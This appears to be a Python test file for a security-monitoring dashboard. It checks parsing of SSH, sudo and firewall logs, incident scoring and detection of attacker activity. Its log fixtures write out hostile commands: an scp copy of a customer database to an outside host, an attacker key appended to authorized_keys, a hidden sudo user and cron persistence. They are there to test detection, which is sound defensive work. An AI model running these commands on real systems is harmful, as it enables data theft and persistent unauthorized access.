        self.assertEqual(payload["incidents"][0]["priority_score"], 100)
        self.assertEqual(payload["incidents"][0]["priority_label"], "CRITICAL")
        self.assertEqual(payload["incidents"][1]["id"], high["id"])
        self.assertEqual(payload["incidents"][1]["owner"], "tier1")
        self.assertIn("age_label", payload["incidents"][0])
        self.assertIn("sla_class", payload["incidents"][0])
        self.assertEqual(payload["incidents"][0]["triage_recommendation"], "LIKELY_TRUE_POSITIVE")
        self.assertEqual(
            payload["incidents"][0]["recommendation"],
            "Immediate containment required. Isolate host, revoke credentials, review all recent activity.",
        )
        self.assertEqual(payload["incidents"][0]["disposition"], "UNTRIAGED")
        self.assertEqual(payload["severity_counts"]["CRITICAL"], 1)
        self.assertEqual(payload["severity_counts"]["HIGH"], 1)

    def test_dashboard_severity_counts_follow_persisted_incident_severity(self):
        stale_alert = self.alert("SSH_BRUTE_FORCE", "HIGH", ip="203.0.113.12", user="operator")
        alert_store.save_alert(stale_alert)
        created = incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "MEDIUM", ip="203.0.113.12", user="operator"),
            [{"time": "10:00:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            dashboard_response = client.get("/")
            data_response = client.get("/dashboard/data")

        html = dashboard_response.get_data(as_text=True)
        payload = data_response.get_json()

        self.assertEqual(created["severity"], "MEDIUM")
        self.assertIn('<td class="severity severity-medium">MEDIUM</td>', html)
        self.assertIn('data-summary-severity="MEDIUM">1</strong>', html)
        self.assertIn('data-summary-severity="HIGH">0</strong>', html)
        self.assertEqual(payload["incidents"][0]["severity"], "MEDIUM")
        self.assertEqual(payload["severity_counts"]["MEDIUM"], 1)
        self.assertEqual(payload["severity_counts"]["HIGH"], 0)

    def test_dashboard_renders_soc_visual_hierarchy_classes(self):
        incident.update_incident(
            self.alert("HOST_COMPROMISE_CRITICAL", "CRITICAL", ip="203.0.113.30", user="root"),
            [{"time": "10:00:00", "event": "privilege_escalation"}],
            success=True,
            compromise=True,
        )

        with dashboard_app.test_client() as client:
            response = client.get("/")

        html = response.get_data(as_text=True)
        self.assertIn("Open Incidents", html)
        self.assertIn("Critical Incidents", html)
        self.assertIn("Resolved Incidents", html)
        self.assertIn("critical-row", html)
        self.assertIn("priority-cell", html)
        self.assertIn('<td class="severity severity-critical">CRITICAL</td>', html)

    def test_dashboard_data_includes_suppression_health_counts(self):
        incident.create_suppression_rule(
            "SUSPICIOUS_LOGIN_NEW_IP",
            "analyst",
            "203.0.113.10",
        )
        incident.create_suppression_rule(
            "SSH_BRUTE_FORCE",
            "operator",
            "203.0.113.11",
            expires_at="2000-01-01 00:00:00",
        )
        incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM"),
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            response = client.get("/dashboard/data")

        self.assertEqual(response.status_code, 200)
        payload = response.get_json()
        self.assertEqual(
            payload["suppression_health"],
            {
                "active_rules": 1,
                "expired_rules": 1,
                "suppressed_alerts": 1,
            },
        )

    def test_dashboard_renders_suppression_health_counters(self):
        incident.create_suppression_rule(
            "SUSPICIOUS_LOGIN_NEW_IP",
            "analyst",
            "203.0.113.10",
        )
        incident.create_suppression_rule(
            "SSH_BRUTE_FORCE",
            "operator",
            "203.0.113.11",
            expires_at="2000-01-01 00:00:00",
        )
        incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM"),
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            response = client.get("/")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertIn("Active suppressions", html)
        self.assertIn('id="activeSuppressionRules">1</strong>', html)
        self.assertIn("Expired suppressions", html)
        self.assertIn('id="expiredSuppressionRules">1</strong>', html)
        self.assertIn("Suppressed alerts", html)
        self.assertIn('id="suppressedAlertsCount">1</strong>', html)
        self.assertIn("activeSuppressionRules.textContent = data.suppression_health.active_rules", html)
        self.assertIn("expiredSuppressionRules.textContent = data.suppression_health.expired_rules", html)
        self.assertIn("suppressedAlertsCount.textContent = data.suppression_health.suppressed_alerts", html)

    def test_dashboard_prioritizes_score_before_triage_state(self):
        triaged_critical = incident.update_incident(
            self.alert("HOST_COMPROMISE_CRITICAL", "CRITICAL", ip="203.0.113.30", user="root"),
            [{"time": "10:00:00", "event": "privilege_escalation"}],
            success=True,
            compromise=True,
        )
        untriaged_high = incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH", ip="203.0.113.31", user="operator"),
            [{"time": "10:01:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )
        incident.update_disposition(triaged_critical["id"], "TRUE_POSITIVE")

        with dashboard_app.test_client() as client:
            data_response = client.get("/dashboard/data")
            page_response = client.get("/")

        self.assertEqual(data_response.status_code, 200)
        payload = data_response.get_json()
        self.assertEqual(payload["incidents"][0]["id"], triaged_critical["id"])
        self.assertEqual(payload["incidents"][0]["priority_score"], 100)
        self.assertEqual(payload["incidents"][1]["id"], untriaged_high["id"])
        self.assertEqual(payload["incidents"][1]["disposition"], "UNTRIAGED")

        self.assertEqual(page_response.status_code, 200)
        html = page_response.get_data(as_text=True)
        self.assertLess(
            html.index(f">{triaged_critical['id']}</a>"),
            html.index(f">{untriaged_high['id']}</a>"),
        )

    def test_incidents_page_disposition_column_and_filter_are_rendered(self):
        created = incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM"),
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )
        incident.update_disposition(created["id"], "FALSE_POSITIVE")

        with dashboard_app.test_client() as client:
            response = client.get("/incidents")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertIn('id="dispositionFilter"', html)
        self.assertIn("<th>Triage</th>", html)
        self.assertIn("<th>Disposition</th>", html)
        self.assertIn('class="triage" data-triage-value="NEEDS_REVIEW" title="NEEDS_REVIEW"', html)
        self.assertIn("Needs Review", html)
        self.assertIn("Likely True Positive", html)
        self.assertIn("Likely False Positive", html)
        self.assertIn('class="recommendation-cell"', html)
        self.assertIn("shortRecommendation(incident.recommendation || incident.triage_recommendation)", html)
        self.assertIn("<th>Context</th>", html)
        self.assertIn('class="disposition">FALSE_POSITIVE</td>', html)
        self.assertIn('localStorage.setItem("soc_disposition", dispositionFilter.value)', html)
        self.assertIn('dispositionFilter.value = localStorage.getItem("soc_disposition") || ""', html)
        self.assertIn("incident.disposition === dispositionFilter.value", html)
        self.assertIn('dispositionFilter.addEventListener("change", filterRows)', html)
        self.assertIn('triageLabel(incident.triage_recommendation)', html)
        self.assertIn('triageCell.dataset.triageValue = incident.triage_recommendation', html)
        self.assertIn("dispositionCell.textContent = incident.disposition", html)
        self.assertEqual(html.count('const dispositionFilter = document.getElementById("dispositionFilter");'), 1)
        self.assertEqual(
            html.count("return searchMatch && ownerMatch && statusMatch && severityMatch && dispositionMatch;"),
            1,
        )
        self.assertEqual(
            html.count('const headers = ["Case", "Summary", "Priority", "Status", "Severity", "Triage", "Owner", "Context", "Updated", "Recommendation", "Disposition", "Seen", "SLA"];'),
            1,
        )

    def test_dashboard_page_has_overview_preview_and_live_refresh(self):
        incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM"),
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            response = client.get("/")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertIn('id="severityChart"', html)
        self.assertIn('id="statusChart"', html)
        self.assertIn('id="previewIncidentRows"', html)
        self.assertIn("Priority Incident Preview", html)
        self.assertIn("View Full Queue", html)
        self.assertIn('href="/incidents"', html)
        self.assertNotIn('id="bulkAssignOwner"', html)
        self.assertIn("setInterval(refreshDashboard, 5000)", html)
        self.assertNotIn('http-equiv="refresh"', html)

    def test_incidents_page_has_owner_filter_bulk_actions_and_live_refresh(self):
        incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM"),
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            response = client.get("/incidents")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertIn('id="ownerFilter"', html)
        self.assertIn('id="dispositionFilter"', html)
        self.assertIn('id="incidentRows"', html)
        self.assertIn('id="selectAllIncidents"', html)
        self.assertIn('id="bulkAssignOwner"', html)
        self.assertIn('id="bulkResolve"', html)
        self.assertIn('id="exportCsv"', html)
        self.assertIn("visible cases", html)
        self.assertIn("exportVisibleCsv", html)
        self.assertIn("currentPageIncidents()", html)
        self.assertIn("renderCurrentPage()", html)
        self.assertIn('searchBox.addEventListener("input", filterRows)', html)
        self.assertIn('ownerFilter.addEventListener("input", filterRows)', html)
        self.assertIn('dispositionFilter.addEventListener("change", filterRows)', html)
        self.assertIn('checkbox.checked = selectedIds.has(incident.id)', html)
        self.assertIn('const selectedIds = selectedIncidentIdSet()', html)
        self.assertNotIn('searchBox.addEventListener("keyup", filterRows)', html)
        self.assertIn("setInterval(refreshDashboard, 5000)", html)
        self.assertNotIn('http-equiv="refresh"', html)

    def test_incidents_page_paginates_queue_and_reports_filtered_visible_count(self):
        for index in range(30):
            incident.update_incident(
                self.alert(
                    "SUSPICIOUS_LOGIN_NEW_IP",
                    "MEDIUM",
                    ip=f"203.0.113.{index}",
                    user=f"analyst{index}",
                ),
                [{"time": "10:00:00", "event": "success_login"}],
                success=True,
                compromise=False,
            )

        with dashboard_app.test_client() as client:
            response = client.get("/incidents")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertEqual(html.count('href="/incidents/CASE-'), 25)
        self.assertIn("Showing 1–25 of 30 visible cases", html)
        self.assertIn('id="pageSizeSelect"', html)
        for size in (10, 25, 50, 100):
            self.assertIn(f'<option value="{size}"', html)
        self.assertIn('id="previousPage"', html)
        self.assertIn('id="nextPage"', html)
        self.assertIn("filteredIncidents = allIncidents.filter(incidentMatchesFilters)", html)
        self.assertIn("incidentCount.textContent = `Showing ${start}–${end} of ${visible} visible cases`", html)
        self.assertIn("const rows = Array.from(document.querySelectorAll(\"#incidentTable tbody tr\"))", html)
        self.assertIn("visibleIncidentCheckboxes()", html)

    def test_correlation_generation(self):
        correlation.reset_state()
        brute_force = self.alert("SSH_BRUTE_FORCE", "HIGH", ip="198.51.100.1")
        port_scan = self.alert("PORT_SCAN", "HIGH", ip="198.51.100.1", user="unknown")
        port_scan["timestamp"] = "2026-04-15 10:05:00"

        self.assertEqual(correlation.correlate_alert(brute_force), [])
        correlated = correlation.correlate_alert(port_scan)

        self.assertEqual(len(correlated), 1)
        self.assertEqual(correlated[0]["type"], "MULTI_STAGE_INTRUSION")
        self.assertEqual(correlated[0]["severity"], "CRITICAL")

    def test_parser_extracts_real_ufw_fields(self):
        event = parse_line(
            "Apr 26 09:14:23 ubuntu kernel: [UFW BLOCK] IN=enp0s3 OUT= "
            "MAC=00 SRC=192.168.56.102 DST=192.168.56.101 LEN=44 "
            "TOS=0x00 PREC=0x00 TTL=64 ID=12345 PROTO=TCP SPT=45678 DPT=80 "
            "WINDOW=1024 RES=0x00 SYN URGP=0"
        )

        self.assertEqual(event["event_type"], "port_probe")
        self.assertEqual(event["timestamp"].strftime("%m-%d %H:%M:%S"), "04-26 09:14:23")
        self.assertEqual(event["src_ip"], "192.168.56.102")
        self.assertEqual(event["ip"], "192.168.56.102")
        self.assertEqual(event["dst_ip"], "192.168.56.101")
        self.assertEqual(event["dst_port"], 80)
        self.assertEqual(event["port"], 80)
        self.assertEqual(event["protocol"], "TCP")
        self.assertEqual(event["action"], "BLOCK")

    def test_parser_extracts_ubuntu_2404_iso_failed_login_fields(self):
        event = parse_line(
            "2026-04-26T18:21:58.498504+01:00 hostname sshd[36819]: "
            "Failed password for invalid user fakeuser from 192.168.56.102 "
            "port 44212 ssh2"
        )
        closed = parse_line(
            "2026-04-26T18:21:58.670242+01:00 hostname sshd[36819]: "
            "Connection closed by invalid user fakeuser 192.168.56.102 "
            "port 44212 [preauth]"
        )

        self.assertEqual(event["event_type"], "failed_login")
        self.assertEqual(event["timestamp"].strftime("%Y-%m-%d %H:%M:%S"), "2026-04-26 18:21:58")
        self.assertEqual(event["user"], "fakeuser")
        self.assertEqual(event["ip"], "192.168.56.102")
        self.assertEqual(event["src_ip"], "192.168.56.102")
        self.assertEqual(event["src_port"], 44212)
        self.assertTrue(event["invalid_user"])
        self.assertIsNone(closed)

    def test_parser_extracts_ubuntu_2404_iso_success_and_sudo_fields(self):
        success = parse_line(
            "2026-04-26T18:22:08.498504+01:00 hostname sshd[36819]: "
            "Accepted password for socuser from 192.168.56.102 "
            "port 44220 ssh2"
        )
        sudo = parse_line(
            "2026-04-26T18:22:20.498504+01:00 hostname sudo:  socuser : "
            "TTY=pts/1 ; PWD=/home/socuser ; USER=root ; COMMAND=/usr/bin/whoami"
        )

        self.assertEqual(success["event_type"], "success_login")
        self.assertEqual(success["timestamp"].strftime("%Y-%m-%d %H:%M:%S"), "2026-04-26 18:22:08")
        self.assertEqual(success["user"], "socuser")
        self.assertEqual(success["ip"], "192.168.56.102")
        self.assertEqual(success["src_ip"], "192.168.56.102")
        self.assertEqual(success["src_port"], 44220)

        live_success = parse_line(
            "2026-04-26T18:22:08.498504+01:00 192.168.56.101 sshd[36819]: "
            "Accepted password for socuser from 192.168.56.102 "
            "port 49780 ssh2"
        )
        self.assertEqual(live_success["event_type"], "success_login")
        self.assertEqual(live_success["user"], "socuser")
        self.assertEqual(live_success["ip"], "192.168.56.102")
        self.assertEqual(live_success["src_ip"], "192.168.56.102")
        self.assertEqual(live_success["src_port"], 49780)

        publickey_success = parse_line(
            "2026-04-26T18:22:09.498504+01:00 192.168.56.101 sshd[36819]: "
            "Accepted publickey for socuser from 192.168.56.102 "
            "port 49781 ssh2: RSA SHA256:abc"
        )
        keyboard_success = parse_line(
            "2026-04-26T18:22:10.498504+01:00 192.168.56.101 sshd[36819]: "
            "Accepted keyboard-interactive/pam for socuser from 192.168.56.102 "
            "port 49782 ssh2"
        )

        self.assertEqual(publickey_success["event_type"], "success_login")
        self.assertEqual(publickey_success["user"], "socuser")
        self.assertEqual(publickey_success["ip"], "192.168.56.102")
        self.assertEqual(publickey_success["src_ip"], "192.168.56.102")
        self.assertEqual(publickey_success["src_port"], 49781)
        self.assertEqual(keyboard_success["event_type"], "success_login")
        self.assertEqual(keyboard_success["user"], "socuser")
        self.assertEqual(keyboard_success["ip"], "192.168.56.102")
        self.assertEqual(keyboard_success["src_ip"], "192.168.56.102")
        self.assertEqual(keyboard_success["src_port"], 49782)

        self.assertEqual(sudo["event_type"], "privilege_escalation")
        self.assertEqual(sudo["timestamp"].strftime("%Y-%m-%d %H:%M:%S"), "2026-04-26 18:22:20")
        self.assertEqual(sudo["user"], "socuser")
        self.assertEqual(sudo["src_ip"], "local")
        self.assertIsNone(sudo["src_port"])
        self.assertEqual(sudo["command"], "/usr/bin/whoami")

    def test_ubuntu_2404_ssh_success_then_sudo_creates_host_compromise(self):
        self.reset_runtime_state()
        log_lines = [
            (
                f"2026-04-26T18:21:{50 + index:02d}.498504+01:00 hostname sshd[36819]: "
                "Failed password for socuser from 192.168.56.102 "
                f"port {44212 + index} ssh2"
            )
            for index in range(5)
        ]
        log_lines.extend(
            [
                "2026-04-26T18:22:00.498504+01:00 hostname sshd[36819]: "
                "Accepted password for socuser from 192.168.56.102 port 44220 ssh2",
                "2026-04-26T18:22:20.498504+01:00 hostname sudo:  socuser : "
                "TTY=pts/1 ; PWD=/home/socuser ; USER=root ; COMMAND=/usr/bin/whoami",
            ]
        )
        emitted_alerts = []

        for line in log_lines:
            event = parse_line(line)
            self.assertIsNotNone(event)

            add_event(event)
            for alert in process_event(event):
                for incident_alert in [alert] + correlation.correlate_alert(alert):
                    timeline, success, compromise = get_timeline(
                        incident_alert["ip"],
                        incident_alert["user"],
                    )
                    if "related_alerts" in incident_alert:
                        timeline = incident_alert["timeline"]
                    elif not timeline:
                        timeline = timeline_from_alert(incident_alert)

                    emitted_alerts.append(incident_alert)
                    incident.update_incident(
                        incident_alert,
                        timeline,
                        success,
                        compromise,
                    )

        alerts_by_type = {alert["type"]: alert for alert in emitted_alerts}
        final_incident = incident.get_incident("192.168.56.102|socuser")

        self.assertIn("SSH_BRUTE_FORCE", alerts_by_type)
        self.assertIn("SSH_BRUTE_FORCE_COMPROMISED", alerts_by_type)
        self.assertIn("PRIVILEGE_ESCALATION", alerts_by_type)
        self.assertIn("HOST_COMPROMISE_CRITICAL", alerts_by_type)
        self.assertEqual(alerts_by_type["PRIVILEGE_ESCALATION"]["ip"], "192.168.56.102")
        self.assertEqual(alerts_by_type["PRIVILEGE_ESCALATION"]["user"], "socuser")
        self.assertEqual(alerts_by_type["PRIVILEGE_ESCALATION"]["command"], "/usr/bin/whoami")
        self.assertEqual(alerts_by_type["HOST_COMPROMISE_CRITICAL"]["ip"], "192.168.56.102")
        self.assertEqual(alerts_by_type["HOST_COMPROMISE_CRITICAL"]["user"], "socuser")
        self.assertEqual(final_incident["alert_type"], "HOST_COMPROMISE_CRITICAL")
        self.assertEqual(final_incident["severity"], "CRITICAL")

    def test_live_sudo_host_ip_enriches_to_attacker_before_compromise_correlation(self):
        self.reset_runtime_state()
        emitted_alerts = []

        for index in range(5):
            event = parse_line(
                f"2026-04-26T18:21:{50 + index:02d}.498504+01:00 hostname sshd[36819]: "
                "Failed password for socuser from 192.168.56.102 "
                f"port {44212 + index} ssh2"
            )
            add_event(event)
            for alert in process_event(event):
                emitted_alerts.extend([alert] + correlation.correlate_alert(alert))

        success = parse_line(
            "2026-04-26T18:22:00.498504+01:00 hostname sshd[36819]: "
            "Accepted password for socuser from 192.168.56.102 port 44220 ssh2"
        )
        add_event(success)
        for alert in process_event(success):
            for incident_alert in [alert] + correlation.correlate_alert(alert):
                timeline, success_detected, compromise = get_timeline(
                    incident_alert["ip"],
                    incident_alert["user"],
                )
                if not timeline:
                    timeline = timeline_from_alert(incident_alert)
                incident.update_incident(
                    incident_alert,
                    timeline,
                    success_detected,
                    compromise,
                )
                emitted_alerts.append(incident_alert)

        sudo = parse_line(
            "2026-04-26T18:22:20.498504+01:00 hostname sudo:  socuser : "
            "TTY=pts/1 ; PWD=/home/socuser ; USER=root ; COMMAND=/usr/bin/whoami"
        )
        sudo["ip"] = "192.168.56.101"
        sudo["src_ip"] = "192.168.56.101"

        add_event(sudo)
        self.assertEqual(sudo["ip"], "192.168.56.102")
        self.assertEqual(sudo["src_ip"], "192.168.56.102")

        for alert in process_event(sudo):
            for incident_alert in [alert] + correlation.correlate_alert(alert):
                timeline, success_detected, compromise = get_timeline(
                    incident_alert["ip"],
                    incident_alert["user"],
                )
                if "related_alerts" in incident_alert:
                    timeline = incident_alert["timeline"]
                elif not timeline:
                    timeline = timeline_from_alert(incident_alert)
                incident.update_incident(
                    incident_alert,
                    timeline,
                    success_detected,
                    compromise,
                )
                emitted_alerts.append(incident_alert)

        alerts_by_type = {alert["type"]: alert for alert in emitted_alerts}
        final_incident = incident.get_incident("192.168.56.102|socuser")
        host_incidents = [
            case for case in incident.list_incidents()
            if case["ip"] == "192.168.56.101" and case["user"] == "socuser"
        ]

        self.assertEqual(alerts_by_type["PRIVILEGE_ESCALATION"]["ip"], "192.168.56.102")
        self.assertEqual(alerts_by_type["HOST_COMPROMISE_CRITICAL"]["ip"], "192.168.56.102")
        self.assertEqual(alerts_by_type["HOST_COMPROMISE_CRITICAL"]["user"], "socuser")
        self.assertEqual(final_incident["alert_type"], "HOST_COMPROMISE_CRITICAL")
        self.assertEqual(final_incident["ip"], "192.168.56.102")
        self.assertEqual(final_incident["user"], "socuser")
        self.assertEqual(host_incidents, [])

    def test_success_login_then_privilege_escalation_promotes_to_host_compromise(self):
        self.reset_runtime_state()
        emitted_alerts = []
        log_lines = [
            "2026-04-26T18:22:00.498504+01:00 192.168.56.101 sshd[36819]: "
            "Accepted password for socuser from 192.168.56.102 port 49780 ssh2",
            "2026-04-26T18:22:20.498504+01:00 192.168.56.101 sudo:  socuser : "
            "TTY=pts/1 ; PWD=/home/socuser ; USER=root ; COMMAND=/usr/bin/whoami",
        ]

        for line in log_lines:
            event = parse_line(line)
            self.assertIsNotNone(event)

            add_event(event)
            for alert in process_event(event):
                for incident_alert in [alert] + correlation.correlate_alert(alert):
                    timeline, success, compromise = get_timeline(
                        incident_alert["ip"],
                        incident_alert["user"],
                    )
                    if "related_alerts" in incident_alert:
                        timeline = incident_alert["timeline"]
                    elif not timeline:
                        timeline = timeline_from_alert(incident_alert)

                    emitted_alerts.append(incident_alert)
                    incident.update_incident(
                        incident_alert,
                        timeline,
                        success,
                        compromise,
                    )

        alerts_by_type = {alert["type"]: alert for alert in emitted_alerts}
        incidents = incident.list_incidents()

        self.assertIn("PRIVILEGE_ESCALATION", alerts_by_type)
        self.assertIn("HOST_COMPROMISE_CRITICAL", alerts_by_type)
        self.assertEqual(alerts_by_type["PRIVILEGE_ESCALATION"]["ip"], "192.168.56.102")
        self.assertEqual(alerts_by_type["HOST_COMPROMISE_CRITICAL"]["ip"], "192.168.56.102")
        self.assertEqual(alerts_by_type["HOST_COMPROMISE_CRITICAL"]["user"], "socuser")
        self.assertEqual(
            alerts_by_type["HOST_COMPROMISE_CRITICAL"]["timeline"],
            [
                {"time": "18:22:00", "event": "success_login"},
                {"time": "18:22:20", "event": "PRIVILEGE_ESCALATION"},
            ],
        )
        self.assertEqual(len(incidents), 1)
        self.assertEqual(incidents[0]["alert_type"], "HOST_COMPROMISE_CRITICAL")
        self.assertEqual(incidents[0]["ip"], "192.168.56.102")
        self.assertEqual(incidents[0]["user"], "socuser")

    def test_single_scp_without_privilege_escalation_emits_only_exfil_attempt(self):
        self.reset_runtime_state()
        emitted_alerts = []
        event = parse_line(
            "2026-04-26T18:24:00.498504+01:00 host bash[4006]: "
            "socuser: COMMAND=scp /tmp/customer.db backup@203.0.113.10:/drop/"
        )
        self.assertIsNotNone(event)

        add_event(event)
        for alert in process_event(event):
            correlated_alerts = correlation.correlate_alert(alert)
            emitted_alerts.extend([alert] + correlated_alerts)

        alerts_by_type = {alert["type"]: alert for alert in emitted_alerts}
        exfil_alert_types = {
            alert["type"]
            for alert in emitted_alerts
            if "EXFILTRATION" in alert["type"]
        }

        self.assertIn("DATA_EXFILTRATION_ATTEMPT", alerts_by_type)
        self.assertEqual(exfil_alert_types, {"DATA_EXFILTRATION_ATTEMPT"})
        self.assertEqual(alerts_by_type["DATA_EXFILTRATION_ATTEMPT"]["severity"], "HIGH")
        self.assertEqual(
            alerts_by_type["DATA_EXFILTRATION_ATTEMPT"]["command"],
            "scp /tmp/customer.db backup@203.0.113.10:/drop/",
        )
        self.assertEqual(
            alerts_by_type["DATA_EXFILTRATION_ATTEMPT"]["remote_target"],
            "backup@203.0.113.10:/drop/",
        )
        self.assertEqual(alerts_by_type["DATA_EXFILTRATION_ATTEMPT"]["tool"], "scp")

    def test_compromise_followed_by_scp_emits_confirmed_data_exfiltration(self):
        self.reset_runtime_state()
        emitted_alerts = []
        log_lines = [
            "2026-04-26T18:22:00.498504+01:00 host sshd[36819]: "
            "Accepted password for socuser from 192.168.56.102 port 49780 ssh2",
            "2026-04-26T18:22:20.498504+01:00 host sudo:  socuser : "
            "TTY=pts/1 ; PWD=/home/socuser ; USER=root ; COMMAND=/usr/bin/whoami",
            "2026-04-26T18:24:00.498504+01:00 host bash[4006]: "
            "socuser: COMMAND=scp /tmp/customer.db backup@203.0.113.10:/drop/",
        ]

        for line in log_lines:
            event = parse_line(line)
            self.assertIsNotNone(event)

            add_event(event)
            for alert in process_event(event):
                correlated_alerts = correlation.correlate_alert(alert)
                emitted_alerts.extend([alert] + correlated_alerts)

        alerts_by_type = {alert["type"]: alert for alert in emitted_alerts}

        self.assertIn("HOST_COMPROMISE_CRITICAL", alerts_by_type)
        self.assertIn("DATA_EXFILTRATION_ATTEMPT", alerts_by_type)
        self.assertIn("DATA_EXFILTRATION_CONFIRMED", alerts_by_type)
        self.assertEqual(alerts_by_type["DATA_EXFILTRATION_ATTEMPT"]["severity"], "HIGH")
        self.assertEqual(
            alerts_by_type["DATA_EXFILTRATION_ATTEMPT"]["command"],
            "scp /tmp/customer.db backup@203.0.113.10:/drop/",
        )
        self.assertEqual(
            alerts_by_type["DATA_EXFILTRATION_ATTEMPT"]["remote_target"],
            "backup@203.0.113.10:/drop/",
        )
        self.assertEqual(alerts_by_type["DATA_EXFILTRATION_ATTEMPT"]["tool"], "scp")
        self.assertEqual(alerts_by_type["DATA_EXFILTRATION_CONFIRMED"]["severity"], "CRITICAL")
        self.assertEqual(alerts_by_type["DATA_EXFILTRATION_CONFIRMED"]["command"], "scp /tmp/customer.db backup@203.0.113.10:/drop/")
        self.assertEqual(alerts_by_type["DATA_EXFILTRATION_CONFIRMED"]["remote_target"], "backup@203.0.113.10:/drop/")
        self.assertEqual(alerts_by_type["DATA_EXFILTRATION_CONFIRMED"]["tool"], "scp")

    def test_authorized_keys_persistence_after_compromise_is_critical(self):
        self.reset_runtime_state()
        for line in (
            "2026-04-26T18:22:00.498504+01:00 host sshd[36819]: "
            "Accepted password for socuser from 192.168.56.102 port 49780 ssh2",
            "2026-04-26T18:22:20.498504+01:00 host sudo:  socuser : "
            "TTY=pts/1 ; PWD=/home/socuser ; USER=root ; COMMAND=/usr/bin/whoami",
        ):
            event = parse_line(line)
            add_event(event)
            process_event(event)

        persistence_event = parse_line(
            "2026-04-26T18:22:30.498504+01:00 host bash[4001]: "
            "socuser: COMMAND=echo ssh-rsa AAAAB3Nza attacker >> ~/.ssh/authorized_keys"
        )
        add_event(persistence_event)
        alerts = process_event(persistence_event)

        persistence_alerts = [
            alert for alert in alerts
            if alert["type"] == "PERSISTENCE_AUTHORIZED_KEYS"
        ]
        self.assertEqual(len(persistence_alerts), 1)
        self.assertEqual(persistence_alerts[0]["severity"], "CRITICAL")
        self.assertEqual(persistence_alerts[0]["ip"], "192.168.56.102")
        self.assertEqual(persistence_alerts[0]["user"], "socuser")
        self.assertEqual(persistence_alerts[0]["timeline"], ["18:22:30"])
        self.assertIn("authorized_keys", persistence_alerts[0]["command"])

    def test_cron_persistence_standalone_is_high(self):
        self.reset_runtime_state()
        event = parse_line(
            "2026-04-26T18:24:00.498504+01:00 host bash[4002]: "
            "analyst: COMMAND=crontab -e"
        )
        alerts = process_event(event)

        persistence_alerts = [
            alert for alert in alerts
            if alert["type"] == "PERSISTENCE_CRON"
        ]
        self.assertEqual(len(persistence_alerts), 1)
        self.assertEqual(persistence_alerts[0]["severity"], "HIGH")
        self.assertEqual(persistence_alerts[0]["ip"], "local")
        self.assertEqual(persistence_alerts[0]["user"], "analyst")

    def test_persistence_rule_registered_once_and_emits_single_alert(self):
        self.reset_runtime_state()
        persistence_rules = [
            rule for rule in RULES
            if getattr(rule, "__name__", "").endswith(".persistence")
        ]
        event = parse_line(
            "2026-04-26T18:24:00.498504+01:00 host bash[4002]: "
            "analyst: COMMAND=crontab -e"
        )
        alerts = process_event(event)
        persistence_alerts = [
            alert for alert in alerts
            if alert["type"].startswith("PERSISTENCE_")
        ]

        self.assertEqual(len(persistence_rules), 1)
        self.assertEqual(len(persistence_alerts), 1)
        self.assertEqual(persistence_alerts[0]["type"], "PERSISTENCE_CRON")

    def test_sudo_admin_user_creation_persistence_is_high(self):
        self.reset_runtime_state()
        event = parse_line(
            "2026-04-26T18:25:00.498504+01:00 host sudo:  analyst : "
            "TTY=pts/1 ; PWD=/home/analyst ; USER=root ; "
            "COMMAND=/usr/sbin/useradd -m -G sudo backupadmin"
        )
        alerts = process_event(event)

        persistence_alerts = [
            alert for alert in alerts
            if alert["type"] == "PERSISTENCE_ADMIN_USER"
        ]
        self.assertEqual(len(persistence_alerts), 1)
        self.assertEqual(persistence_alerts[0]["severity"], "HIGH")
        self.assertEqual(persistence_alerts[0]["ip"], "local")
        self.assertEqual(persistence_alerts[0]["user"], "analyst")
        self.assertIn("useradd", persistence_alerts[0]["command"])

    def test_standalone_ssh_command_emits_lateral_movement_high(self):
        self.reset_runtime_state()
        event = parse_line(
            "2026-04-26T18:26:00.498504+01:00 host bash[4003]: "
            "analyst: COMMAND=ssh backup@10.0.0.22"
        )
        alerts = process_event(event)

        lateral_alerts = [
            alert for alert in alerts
            if alert["type"] == "LATERAL_MOVEMENT_SSH"
        ]
        self.assertEqual(len(lateral_alerts), 1)
        self.assertEqual(lateral_alerts[0]["severity"], "HIGH")
        self.assertEqual(lateral_alerts[0]["ip"], "local")
        self.assertEqual(lateral_alerts[0]["user"], "analyst")
        self.assertEqual(lateral_alerts[0]["command"], "ssh backup@10.0.0.22")
        self.assertEqual(lateral_alerts[0]["remote_target"], "10.0.0.22")
        self.assertEqual(lateral_alerts[0]["tool"], "ssh")

    def test_scp_and_rsync_commands_emit_lateral_movement_high(self):
        self.reset_runtime_state()
        commands = (
            "scp /tmp/archive.tar.gz backup@10.0.0.22:/drop/",
            "rsync -az /var/log/ backup@10.0.0.23:/drop/logs/",
        )

        for command in commands:
            with self.subTest(command=command):
                event = parse_line(
                    "2026-04-26T18:26:00.498504+01:00 host bash[4004]: "
                    f"analyst: COMMAND={command}"
                )
                alerts = process_event(event)
                lateral_alerts = [
                    alert for alert in alerts
                    if alert["type"] == "LATERAL_MOVEMENT_SSH"
                ]

                self.assertEqual(len(lateral_alerts), 1)
                self.assertEqual(lateral_alerts[0]["severity"], "HIGH")
                self.assertEqual(lateral_alerts[0]["command"], command)

